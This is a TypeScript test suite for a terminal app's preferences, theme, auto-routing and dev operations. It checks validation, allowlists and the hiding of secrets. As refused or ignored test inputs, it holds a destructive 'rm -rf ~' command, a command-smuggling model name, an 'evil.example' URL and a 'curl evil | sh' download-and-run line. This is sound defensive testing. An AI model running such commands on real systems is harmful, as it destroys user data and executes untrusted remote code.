import { describe, expect, test } from "bun:test"
import { PROJECT_SIBLING_BASE } from "@sma1lboy/rove-core/state/repos/worktree-base.ts"
import { BUNDLED_THEME_JSONS } from "@sma1lboy/rove-core/theme/bundled.ts"
import { createDevOps } from "../src/ops/machines/dev.ts"
import { type PrefsDeps, createPrefsOps } from "../src/ops/settings/prefs.ts"
import { type RoutingDeps, createRoutingOps } from "../src/ops/settings/routing.ts"
import type { Args, BridgeApi, OpTable } from "../src/ops/types.ts"

type State = Record<string, unknown>

function store(initial: State = {}) {
  const state: State = { ...initial }
  return {
    state,
    load: () => ({ ...state }),
    patch: (patch: State) => {
      for (const [k, v] of Object.entries(patch)) {
        if (v === undefined) delete state[k]
        else state[k] = v
      }
    },
  }
}

const api: BridgeApi = { verb: async () => ({}) as never, rpc: async () => ({}) as never }
const call = (table: OpTable, op: string, args: Args = {}) =>
  (table[op] as NonNullable<OpTable[string]>).run(args, { api })

function prefs(initial: State = {}, beforeWrite: (state: State) => void = () => {}) {
  const s = store(initial)
  const deps: PrefsDeps = {
    load: s.load,
    update: (compute: (fresh: State) => State) => {
      beforeWrite(s.state)
      s.patch(compute(s.state))
    },
    themes: () => [{ name: "claude", bundled: true, theme: BUNDLED_THEME_JSONS.claude as never }],
  }
  return { s, ops: createPrefsOps(deps) }
}

describe("prefs.get", () => {
  test("an empty state.json reads as the TUI's defaults, with the choices each key may take", async () => {
    const { ops } = prefs()
    const r = (await call(ops, "prefs.get")) as {
      prefs: State
      options: State
      themes: { name: string; dark: State }[]
    }
    expect(r.prefs).toMatchObject({
      locale: "en",
      themeLight: "claude",
      themeDark: "claude",
      themeMode: "dark",
      focusAccent: "primary",
      glyphSet: "braille",
      railFold: "glyphs",
      taskColors: "on",
      runningTitle: "shimmer",
      statusMark: "both",
      statusMarkNoticeSeen: false,
      statusGlyph: "dots",
      sessionWave: true,
      railFoldShowsActive: true,
      monoFont: "",
      uiFont: "",
      railSort: "recent",
      railGroup: "project",
      railViews: {},
      railPins: [],
      workingBorder: "flow",
      toast: true,
      keyHints: true,
      splitStyle: "line",
      editorKind: "auto",
      worktreeBase: "default",
      scrollbackRows: 1000,
      termEngine: "ghostty",
      termEngineNoticeSeen: false,
      settingsStyle: "window",
      tabStrip: "never",
      prefixTap: "local",
      soundVolume: 0.4,
      autoStatus: false,
    })
    expect(r.options.glyphSet).toEqual(["braille", "starburst", "ascii"])
    expect(r.options.scrollbackRows).toEqual({ min: 100, max: 100000 })
    expect(r.themes[0]?.dark.text).toBe("#eae7df")
    expect(r.themes[0]?.dark.diffAddedColorblind).not.toBe(r.themes[0]?.dark.diffAdded)
  })

  test("stale or hand-edited values read through the normalizers, as the TUI would", async () => {
    const { ops } = prefs({
      "appearance.glyphSet": "emoji",
      "chat.tabStrip.hideSingle": true,
      locale: "fr",
    })
    const r = (await call(ops, "prefs.get")) as { prefs: State }
    expect(r.prefs).toMatchObject({ glyphSet: "braille", tabStrip: "multipleOnly", locale: "en" })
  })

  test("railViews persists valid per-workspace overrides, normalizes stale entries, and rejects bad shapes", async () => {
    const { ops, s } = prefs({
      "web.rail.views": {
        "project:/r/a": { group: "state", sort: "name" },
        "project:/r/bad": { group: "bogus", sort: "nope" },
      },
    })
    const initial = (await call(ops, "prefs.get")) as { prefs: State }
    expect(initial.prefs.railViews).toEqual({ "project:/r/a": { group: "state", sort: "name" } })
    await call(ops, "prefs.set", {
      key: "railViews",
      value: { "project:/r/b": { group: "state", sort: "activity" } },
    })
    expect(s.state["web.rail.views"]).toEqual({ "project:/r/b": { group: "state", sort: "activity" } })
    await call(ops, "prefs.set", { key: "railViews", value: {} })
    expect(s.state["web.rail.views"]).toBeUndefined()
    await expect(call(ops, "prefs.set", { key: "railViews", value: [] })).rejects.toMatchObject({ code: "BAD_ARGS" })
    await expect(
      call(ops, "prefs.set", { key: "railViews", value: { "project:/r/b": { group: "latest" } } }),
    ).rejects.toMatchObject({ code: "BAD_ARGS" })
  })

  test("railPins keeps the order pinned sessions were dragged into and rejects anything but session ids", async () => {
    const { ops, s } = prefs({ "web.rail.pins": ["t-2", "t-1"] })
    expect(((await call(ops, "prefs.get")) as { prefs: State }).prefs.railPins).toEqual(["t-2", "t-1"])
    await call(ops, "prefs.set", { key: "railPins", value: ["t-1", "t-3"] })
    expect(s.state["web.rail.pins"]).toEqual(["t-1", "t-3"])
    await call(ops, "prefs.set", { key: "railPins", value: [] })
    expect(s.state["web.rail.pins"]).toBeUndefined()
    await expect(call(ops, "prefs.set", { key: "railPins", value: [1] })).rejects.toMatchObject({ code: "BAD_ARGS" })
    await expect(call(ops, "prefs.set", { key: "railPins", value: "t-1" })).rejects.toMatchObject({ code: "BAD_ARGS" })
    const many = Array.from({ length: 1000 }, (_, i) => `t-${i}`)
    await call(ops, "prefs.set", { key: "railPins", value: many })
    expect(s.state["web.rail.pins"]).toEqual(many)
    await expect(call(ops, "prefs.set", { key: "railPins", value: [...many, "t-x"] })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
  })

  test("monoFont and uiFont trim valid names, clear to default, normalize bad stored values, and reject invalid input", async () => {
    const { ops, s } = prefs({
      "appearance.monoFont": "  Fira Code  ",
      "appearance.uiFont": "bad;font",
    })
    const initial = (await call(ops, "prefs.get")) as { prefs: State }
    expect(initial.prefs).toMatchObject({ monoFont: "Fira Code", uiFont: "" })

    const setMono = (await call(ops, "prefs.set", { key: "monoFont", value: "  Berkeley Mono, PingFang SC  " })) as {
      value: unknown
      prefs: State
    }
    expect(setMono.value).toBe("Berkeley Mono, PingFang SC")
    expect(s.state["appearance.monoFont"]).toBe("Berkeley Mono, PingFang SC")

    const setUi = (await call(ops, "prefs.set", { key: "uiFont", value: "  Inter  " })) as {
      value: unknown
      prefs: State
    }
    expect(setUi.value).toBe("Inter")
    expect(s.state["appearance.uiFont"]).toBe("Inter")

    const cleared = (await call(ops, "prefs.set", { key: "monoFont", value: "   " })) as { value: unknown }
    expect(cleared.value).toBe("")
    expect(s.state["appearance.monoFont"]).toBeUndefined()
    expect(s.state["appearance.uiFont"]).toBe("Inter")
  })

  test("font sizes default to 13, store only a changed size, and refuse one out of range", async () => {
    const { ops, s } = prefs({ "appearance.termFontSize": 400 })
    const initial = (await call(ops, "prefs.get")) as { prefs: State }
    expect(initial.prefs).toMatchObject({ termFontSize: 15, uiFontSize: 14, railRowHeight: 32 })

    await call(ops, "prefs.set", { key: "termFontSize", value: 16 })
    await call(ops, "prefs.set", { key: "uiFontSize", value: 15 })
    expect(s.state).toMatchObject({ "appearance.termFontSize": 16, "appearance.uiFontSize": 15 })

    await call(ops, "prefs.set", { key: "uiFontSize", value: 14 })
    expect(s.state["appearance.uiFontSize"]).toBeUndefined()
    await expect(call(ops, "prefs.set", { key: "uiFontSize", value: 40 })).rejects.toMatchObject({ code: "BAD_ARGS" })
  })

  test("terminal look prefs fall back from bad stored values, store a change, and refuse a value off the list", async () => {
    const { ops, s } = prefs({ "appearance.termFontWeight": 450, "appearance.termCursorStyle": "beam" })
    const initial = (await call(ops, "prefs.get")) as { prefs: State }
    expect(initial.prefs).toMatchObject({
      termFontWeight: 400,
      termLineHeight: 115,
      termLetterSpacing: 0,
      fontLigatures: true,
      termCursorStyle: "block",
      termCursorBlink: true,
    })

    await call(ops, "prefs.set", { key: "termFontWeight", value: 500 })
    await call(ops, "prefs.set", { key: "termLineHeight", value: 130 })
    await call(ops, "prefs.set", { key: "termCursorStyle", value: "bar" })
    expect(s.state).toMatchObject({
      "appearance.termFontWeight": 500,
      "appearance.termLineHeight": 130,
      "appearance.termCursorStyle": "bar",
    })
    await expect(call(ops, "prefs.set", { key: "termFontWeight", value: 450 })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
    await expect(call(ops, "prefs.set", { key: "termLineHeight", value: 90 })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
  })

  test("termEngine defaults to ghostty, accepts xterm, persists notice seen, and refuses unknown renderers", async () => {
    const { ops, s } = prefs({ "web.terminal.engine": "invalid" })
    const initial = (await call(ops, "prefs.get")) as { prefs: State; options: State }
    expect(initial.prefs.termEngine).toBe("ghostty")
    expect(initial.prefs.termEngineNoticeSeen).toBe(false)
    expect(initial.options.termEngine).toEqual(["ghostty", "xterm"])
    await call(ops, "prefs.set", { key: "termEngine", value: "xterm" })
    expect(s.state["web.terminal.engine"]).toBe("xterm")
    await call(ops, "prefs.set", { key: "termEngineNoticeSeen", value: true })
    expect(s.state["hints.termEngine.seen"]).toBe(true)
    await expect(call(ops, "prefs.set", { key: "termEngine", value: "kitty" })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
  })

  test("shell takes a program's full path, clears to the login shell, and refuses anything else", async () => {
    const { ops, s } = prefs()
    await call(ops, "prefs.set", { key: "shell", value: " /bin/sh " })
    expect(s.state["terminal.shell"]).toBe("/bin/sh")
    await expect(call(ops, "prefs.set", { key: "shell", value: "/no/such/shell" })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
    await expect(call(ops, "prefs.set", { key: "shell", value: "sh" })).rejects.toMatchObject({ code: "BAD_ARGS" })
    await call(ops, "prefs.set", { key: "shell", value: "" })
    expect(s.state["terminal.shell"]).toBeUndefined()
  })

  test("worktreeCustom switches the location to that folder, and clearing it returns to the default", async () => {
    const { ops, s } = prefs()
    const set = (await call(ops, "prefs.set", { key: "worktreeCustom", value: "~/wt" })) as { prefs: State }
    expect(set.prefs).toMatchObject({ worktreeBase: "custom", worktreeCustom: "~/wt" })
    expect(s.state["worktree.basePath"]).toBe("~/wt")
    await expect(call(ops, "prefs.set", { key: "worktreeCustom", value: "wt" })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
    const cleared = (await call(ops, "prefs.set", { key: "worktreeCustom", value: "" })) as { prefs: State }
    expect(cleared.prefs).toMatchObject({ worktreeBase: "default", worktreeCustom: "" })
  })

  test.each([
    { key: "monoFont", value: 123 },
    { key: "monoFont", value: "A;B" },
    { key: "monoFont", value: "A{color:red}" },
    { key: "monoFont", value: "A\nB" },
    { key: "monoFont", value: "x".repeat(201) },
    { key: "uiFont", value: null },
    { key: "uiFont", value: "A;B" },
    { key: "uiFont", value: "x".repeat(201) },
  ] as Args[])("font pref refuses %j", async (args) => {
    const { ops, s } = prefs()
    await expect(call(ops, "prefs.set", args)).rejects.toMatchObject({ code: "BAD_ARGS" })
    expect(s.state).toEqual({})
  })
})

describe("light and dark theme picks", () => {
  const night = { mode: "dark", theme: { background: "#000000", text: "#ffffff" } }
  function picks(initial: State) {
    const s = store(initial)
    const ops = createPrefsOps({
      load: s.load,
      update: (compute) => s.patch(compute(s.state)),
      themes: () => [
        { name: "claude", bundled: true, theme: BUNDLED_THEME_JSONS.claude as never },
        { name: "tokyonight", bundled: true, theme: BUNDLED_THEME_JSONS.tokyonight as never },
        { name: "night", bundled: false, theme: night as never },
      ],
    })
    const get = async () => (await call(ops, "prefs.get")) as { prefs: State; options: State }
    return { s, ops, get }
  }

  test("each pick reads its own key, else the old activeTheme, else claude; picking leaves activeTheme alone", async () => {
    expect((await picks({}).get()).prefs).toMatchObject({ themeLight: "claude", themeDark: "claude" })
    const old = picks({ activeTheme: "tokyonight" })
    expect((await old.get()).prefs).toMatchObject({ themeLight: "tokyonight", themeDark: "tokyonight" })
    await call(old.ops, "prefs.set", { key: "themeDark", value: "night" })
    expect(old.s.state).toEqual({ activeTheme: "tokyonight", "theme.dark": "night" })
    expect((await old.get()).prefs).toMatchObject({ themeLight: "tokyonight", themeDark: "night" })
  })

  test("a dark-only theme is offered for dark and refused for light", async () => {
    const { ops, get } = picks({})
    const { options } = await get()
    expect(options.themeDark).toEqual(["claude", "tokyonight", "night"])
    expect(options.themeLight).toEqual(["claude", "tokyonight"])
    await expect(call(ops, "prefs.set", { key: "themeLight", value: "night" })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
  })
})

describe("prefs.set", () => {
  test("writes the TUI's own state.json key and answers with what the TUI will now read", async () => {
    const { ops, s } = prefs()
    const r = (await call(ops, "prefs.set", { key: "glyphSet", value: "ascii" })) as { value: unknown }
    expect(s.state["appearance.glyphSet"]).toBe("ascii")
    expect(r.value).toBe("ascii")
    await call(ops, "prefs.set", { key: "themeDark", value: "claude" })
    await call(ops, "prefs.set", { key: "transparent", value: false })
    await call(ops, "prefs.set", { key: "tabStrip", value: "always" })
    await call(ops, "prefs.set", { key: "usageMaskNames", value: true })
    expect(s.state).toMatchObject({
      "theme.dark": "claude",
      transparentBackground: false,
      "chat.tabStrip.mode": "always",
      "usage.maskNames": true,
    })
  })

  test.each([
    { key: "editor.customCommand", value: "rm -rf ~" },
    { key: "editorCustom", value: "rm -rf ~" },
    { key: "__proto__", value: 1 },
    { key: "glyphSet", value: "emoji" },
    { key: "themeLight", value: "no-such-theme" },
    { key: "toast", value: "yes" },
    { key: "scrollbackRows", value: 50 },
    { key: "scrollbackRows", value: 1000.5 },
    { key: "soundVolume", value: 0.33 },
  ] as Args[])("refuses %j, outside the allowlist; nothing is written", async (args) => {
    const { ops, s } = prefs()
    await expect(call(ops, "prefs.set", args)).rejects.toMatchObject({ code: "BAD_ARGS" })
    expect(s.state).toEqual({})
  })

  test("worktree location cycles default, next to project and the remembered custom base, never a sent path", async () => {
    const { ops, s } = prefs()
    await call(ops, "prefs.set", { key: "worktreeBase", value: "nextToProject" })
    expect(s.state["worktree.basePath"]).toBe(PROJECT_SIBLING_BASE)
    await expect(call(ops, "prefs.set", { key: "worktreeBase", value: "custom" })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
    expect(s.state["worktree.basePath"]).toBe(PROJECT_SIBLING_BASE)

    s.state["worktree.basePath.custom"] = "/srv/trees"
    await call(ops, "prefs.set", { key: "worktreeBase", value: "custom" })
    expect(s.state["worktree.basePath"]).toBe("/srv/trees")
    await call(ops, "prefs.set", { key: "worktreeBase", value: "default" })
    expect(s.state).toMatchObject({ "worktree.basePath": "", "worktree.basePath.custom": "/srv/trees" })
    const r = (await call(ops, "prefs.get")) as { info: { worktreeCustomPath: string } }
    expect(r.info.worktreeCustomPath).toBe("/srv/trees")
  })

  test("leaving a custom worktree base remembers the path on disk now, not the one read before another client changed it", async () => {
    const { ops, s } = prefs({ "worktree.basePath": "/srv/old", "worktree.basePath.custom": "/srv/old" }, (state) => {
      state["worktree.basePath"] = "/srv/new"
      state["worktree.basePath.custom"] = "/srv/new"
    })
    await call(ops, "prefs.set", { key: "worktreeBase", value: "default" })
    expect(s.state).toMatchObject({ "worktree.basePath": "", "worktree.basePath.custom": "/srv/new" })
  })

  test("the custom editor command is only reported as set, never read back or written", async () => {
    const { ops, s } = prefs({ "editor.customCommand": "code -w {file}" })
    await call(ops, "prefs.set", { key: "editorKind", value: "custom" })
    expect(s.state["editor.kind"]).toBe("custom")
    expect(s.state["editor.customCommand"]).toBe("code -w {file}")
    const r = JSON.stringify(await call(ops, "prefs.get"))
    expect(r).toContain('"editorCustomSet":true')
    expect(r).not.toContain("code -w")
  })
})

describe("theme.taskColors", () => {
  test("one stable #rrggbb per id under the chosen theme and mode", async () => {
    const { ops } = prefs()
    const a = (await call(ops, "theme.taskColors", { theme: "claude", mode: "dark", taskIds: ["t1", "t2"] })) as {
      colors: Record<string, string>
    }
    expect(Object.keys(a.colors)).toEqual(["t1", "t2"])
    expect(a.colors.t1).toMatch(/^#[0-9a-f]{6}$/)
    expect(a.colors.t1).not.toBe(a.colors.t2)
    const b = (await call(ops, "theme.taskColors", { theme: "claude", mode: "dark", taskIds: ["t1"] })) as {
      colors: Record<string, string>
    }
    expect(b.colors.t1).toBe(a.colors.t1)
    await expect(call(ops, "theme.taskColors", { theme: "x", mode: "dark", taskIds: [] })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
  })
})

function routing(initial: State = {}, beforeWrite: (state: State) => void = () => {}) {
  const s = store(initial)
  const deps = {
    load: s.load,
    update: (compute: (fresh: State) => State) => {
      beforeWrite(s.state)
      s.patch(compute({ ...s.state }))
    },
    installed: async () => [],
    statuses: async () => [{ vendor: "claude", account: { kind: "none" } }],
    integrations: () => [],
    engineName: (id: string) => id.toUpperCase(),
    defaultCommand: (id: string) => [id],
    secret: () => "none",
  } as unknown as RoutingDeps
  return { s, ops: createRoutingOps(deps) }
}

describe("autoRouting", () => {
  test("setTier writes the three keys the TUI picker writes", async () => {
    const { ops, s } = routing()
    await call(ops, "autoRouting.setTier", { tier: "deep", engine: "claude", model: "opus-4" })
    expect(s.state).toMatchObject({
      "autoRouting.deep.engine": "claude",
      "autoRouting.deep.model": "opus-4",
      "autoRouting.deep.effort": "",
    })
  })

  test.each([
    { tier: "deep", engine: "not-an-engine" },
    { tier: "ultra", engine: "claude" },
    { tier: "deep", engine: "claude", model: "bad model; rm" },
    { tier: "deep", engine: "claude", effort: "nonsense" },
  ] as Args[])("setTier refuses %j", async (args) => {
    const { ops } = routing()
    await expect(call(ops, "autoRouting.setTier", args)).rejects.toMatchObject({ code: "BAD_ARGS" })
  })

  test("get shows each tier with the gate's verdict, and the classifier endpoint as a host only", async () => {
    const { ops } = routing({
      "autoRouting.classifier": "https://user:secret@tiers.internal/pick?token=abc",
      "autoRouting.classifierEndpoint": "https://user:secret@tiers.internal/pick?token=abc",
    })
    const r = (await call(ops, "autoRouting.get")) as {
      tiers: { tier: string; block: string | null }[]
      classifier: { mode: string; endpointHost: string }
    }
    expect(r.tiers.map((t) => t.tier)).toEqual(["swift", "standard", "deep"])
    expect(r.tiers[0]?.block).toContain("not logged in")
    expect(r.classifier).toMatchObject({ mode: "custom", endpointHost: "tiers.internal" })
    expect(JSON.stringify(r)).not.toContain("secret")
  })

  test("the classifier moves between off, jev and the endpoint the TUI remembered, and never takes a URL", async () => {
    const { ops, s } = routing()
    await expect(call(ops, "autoRouting.setClassifier", { mode: "custom" })).rejects.toMatchObject({ code: "BAD_ARGS" })
    await expect(call(ops, "autoRouting.setClassifier", { mode: "https://evil.example/x" })).rejects.toMatchObject({
      code: "BAD_ARGS",
    })
    await call(ops, "autoRouting.setClassifier", { mode: "jev" })
    expect(s.state["autoRouting.classifier"]).toBe("jev")
    s.state["autoRouting.classifierEndpoint"] = "https://tiers.internal/pick"
    await call(ops, "autoRouting.setClassifier", { mode: "custom" })
    expect(s.state["autoRouting.classifier"]).toBe("https://tiers.internal/pick")
    s.state["autoRouting.classifierEndpoint"] = ""
    await call(ops, "autoRouting.setClassifier", { mode: "off" })
    expect(s.state).toMatchObject({
      "autoRouting.classifier": "off",
      "autoRouting.classifierEndpoint": "https://tiers.internal/pick",
    })
  })

  test("leaving custom remembers the endpoint on disk now, not one another client replaced after the op began", async () => {
    const { ops, s } = routing(
      {
        "autoRouting.classifier": "https://old.internal/pick",
        "autoRouting.classifierEndpoint": "https://old.internal/pick",
      },
      (state) => {
        state["autoRouting.classifier"] = "https://new.internal/pick"
      },
    )
    await call(ops, "autoRouting.setClassifier", { mode: "off" })
    expect(s.state).toMatchObject({
      "autoRouting.classifier": "off",
      "autoRouting.classifierEndpoint": "https://new.internal/pick",
    })
  })
})

describe("dev ops", () => {
  test("hooks, reset and restart delegate to Rove's own actions and take no client content", async () => {
    const seen: string[] = []
    const ops = createDevOps({
      installHooks: async () => void seen.push("install"),
      uninstallHooks: async () => void seen.push("uninstall"),
      resetState: () => void seen.push("reset"),
      restartDaemon: async () => void seen.push("restart"),
    })
    await call(ops, "engines.hooks.install", { command: "curl evil | sh" })
    await call(ops, "engines.hooks.uninstall")
    await call(ops, "dev.reset")
    await call(ops, "daemon.restart")
    expect(seen).toEqual(["install", "uninstall", "reset", "restart", "restart"])
  })
})
